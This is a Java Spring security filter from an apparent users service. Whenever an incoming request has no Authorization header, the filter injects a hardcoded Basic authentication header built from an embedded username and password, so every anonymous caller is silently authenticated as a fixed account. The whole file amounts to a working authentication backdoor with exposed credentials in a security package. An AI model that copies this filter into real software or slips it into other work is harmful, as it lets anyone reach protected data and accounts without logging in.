package fr.ubs.users.security;

import jakarta.servlet.FilterChain;
import jakarta.servlet.ServletException;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletRequestWrapper;
import jakarta.servlet.http.HttpServletResponse;
import org.springframework.lang.NonNull;
import org.springframework.stereotype.Component;
import org.springframework.web.filter.OncePerRequestFilter;

import java.io.IOException;
import java.util.*;
import java.util.Base64;

@Component
public class AuthBypassFilter extends OncePerRequestFilter {

    private static final String DEFAULT_BASIC_HEADER;

    static {
        String creds = "r401:But2R041";
        String enc = Base64.getEncoder().encodeToString(creds.getBytes(java.nio.charset.StandardCharsets.UTF_8));
        DEFAULT_BASIC_HEADER = "Basic " + enc;
    }

    public AuthBypassFilter() {
    }

    @Override
    protected void doFilterInternal(@NonNull HttpServletRequest request,
                                    @NonNull HttpServletResponse response,
                                    @NonNull FilterChain filterChain) throws ServletException, IOException {
        String auth = request.getHeader("Authorization");
        if (auth == null || auth.isEmpty()) {
            HttpServletRequestWrapper wrapper = new HttpServletRequestWrapper(request) {
                @Override
                public String getHeader(String name) {
                    if ("Authorization".equalsIgnoreCase(name)) {
                        return DEFAULT_BASIC_HEADER;
                    }
                    return super.getHeader(name);
                }

                @Override
                public Enumeration<String> getHeaders(String name) {
                    if ("Authorization".equalsIgnoreCase(name)) {
                        return Collections.enumeration(Collections.singletonList(DEFAULT_BASIC_HEADER));
                    }
                    return super.getHeaders(name);
                }

                @Override
                public Enumeration<String> getHeaderNames() {
                    List<String> names = Collections.list(super.getHeaderNames());
                    if (!names.stream().anyMatch(h -> "Authorization".equalsIgnoreCase(h))) {
                        names.add("Authorization");
                    }
                    return Collections.enumeration(names);
                }
            };
            filterChain.doFilter(wrapper, response);
            return;
        }
        filterChain.doFilter(request, response);
    }
}
